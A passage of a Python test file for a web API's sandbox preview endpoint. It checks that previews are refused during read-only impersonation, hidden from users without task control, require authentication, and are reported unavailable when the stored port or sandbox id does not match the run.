        mock_get_sandbox_class.assert_not_called()

    def test_preview_is_refused_during_read_only_impersonation(self):
        task = self.create_task()
        run = self._create_run(task, self._ready_state())

        with (
            patch("products.tasks.backend.presentation.views.api.is_read_only_impersonation", return_value=True),
            patch(self.SANDBOX_CLASS_TARGET) as mock_get_sandbox_class,
        ):
            response = self.client.get(self._preview_url(task, run))

        self.assertEqual(response.status_code, status.HTTP_403_FORBIDDEN)
        self.assertEqual(response.json()["code"], "impersonation_read_only")
        mock_get_sandbox_class.assert_not_called()

    def test_preview_on_a_public_channel_task_needs_task_control(self):
        owner = self.create_organization_user("preview-owner")
        channel = Channel.objects.unscoped().create(team=self.team, name="preview-shared", created_by=owner)
        task = self.create_task(created_by=owner)
        task.channel = channel
        task.save(update_fields=["channel"])
        run = self._create_run(task, self._ready_state())

        with patch(self.SANDBOX_CLASS_TARGET) as mock_get_sandbox_class:
            response = self.client.get(self._preview_url(task, run))

        self.assertEqual(response.status_code, status.HTTP_404_NOT_FOUND)
        mock_get_sandbox_class.assert_not_called()
        self.assertEqual(
            self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/").status_code, status.HTTP_200_OK
        )

    def test_preview_requires_authentication(self):
        task = self.create_task()
        run = self._create_run(task, self._ready_state())
        self.client.force_authenticate(None)

        response = self.client.get(self._preview_url(task, run))

        self.assertEqual(response.status_code, status.HTTP_401_UNAUTHORIZED)

    def test_run_detail_reports_whether_a_preview_is_available(self):
        task = self.create_task()
        without_preview = self._create_run(task, {"sandbox_id": "sandbox-1"})
        with_preview = self._create_run(task, self._ready_state())

        base_url = f"/api/projects/@current/tasks/{task.id}/runs"
        self.assertFalse(self.client.get(f"{base_url}/{without_preview.id}/").json()["preview_available"])
        self.assertTrue(self.client.get(f"{base_url}/{with_preview.id}/").json()["preview_available"])

    @parameterized.expand(
        [
            ("other_port", {"port": 8080}),
            ("rotated_sandbox", {"sandbox_id": "sandbox-2"}),
        ]
    )
    def test_preview_state_that_does_not_match_the_run_is_not_ready(self, _name, override):
        task = self.create_task()
        state = self._ready_state()
        state["dev_stack_preview"].update(override)
        run = self._create_run(task, state)

        with patch(self.SANDBOX_CLASS_TARGET) as mock_get_sandbox_class:
            response = self.client.get(self._preview_url(task, run))

        self.assertEqual(response.status_code, status.HTTP_200_OK)
        self.assertIn("ready yet", response.content.decode())
        mock_get_sandbox_class.assert_not_called()
        self.assertFalse(
            self.client.get(f"/api/projects/@current/tasks/{task.id}/runs/{run.id}/").json()["preview_available"]
        )
